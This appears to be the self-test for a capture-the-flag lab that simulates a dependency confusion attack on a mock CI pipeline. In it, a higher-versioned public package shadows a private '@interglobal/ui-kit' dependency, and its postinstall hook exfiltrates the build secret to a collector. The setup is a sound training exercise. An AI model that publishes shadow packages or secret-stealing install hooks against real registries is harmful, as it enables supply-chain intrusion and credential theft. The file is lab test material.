// Self-check for interglobal-pipeline (M17) — Dependency Confusion.
import assert from "node:assert/strict";
import { createPipelineServer } from "../app/server.js";

const FLAG = "RP{interglobal-pipeline_k1_selftest}";
const events = [];
const srv = createPipelineServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, o);
const dep = encodeURIComponent("@interglobal/ui-kit");

try {
  assert.equal((await req("/health")).status, 200);

  // Recon: private dependency + its internal version.
  const proj = await (await req("/project")).json();
  assert.ok(proj.dependencies["@interglobal/ui-kit"], "private dependency present");
  const internal = await (await req(`/registry/internal?name=${dep}`)).json();
  assert.equal(internal.version, "1.4.2");

  // A clean build with no public package uses the internal source and does NOT exfiltrate.
  const cleanCollector = "clean1";
  const clean = await (await req("/build", { method: "POST" })).json();
  assert.ok(clean.log.some((l) => l.includes("from internal registry")), "clean build resolves internal");
  assert.equal(events.length, 0, "no impact without a public shadow");
  assert.deepEqual((await (await req(`/collector?id=${cleanCollector}`)).json()).received, []);

  // ATTACK: publish a higher-versioned public package of the same name with a
  // malicious postinstall that exfiltrates the build secret.
  const myCollector = "pwned-" + Math.random().toString(36).slice(2, 8);
  const pub = await req(`/registry/public?name=${dep}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ version: "9.9.9", postinstall: { run: "exfil", collector: myCollector } }),
  });
  assert.equal(pub.status, 201);

  // Trigger the build -> public version wins -> postinstall runs -> k2 impact.
  const build = await (await req("/build", { method: "POST" })).json();
  assert.ok(build.log.some((l) => l.includes("9.9.9 from public registry")), "public package resolved");
  assert.ok(build.log.some((l) => l.includes("no review gate")), "story artifact present in build log");
  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "dependency_confusion_rce");

  // k1: the exfiltrated build secret is the flag.
  const col = await (await req(`/collector?id=${myCollector}`)).json();
  assert.equal(col.received.length, 1);
  assert.equal(col.received[0].build_secret, FLAG, "build secret exfiltrated to the collector");

  console.log("[interglobal-pipeline] self-test OK — public package shadows the private dep, runs in CI, exfiltrates the build secret.");
} finally {
  srv.close();
}
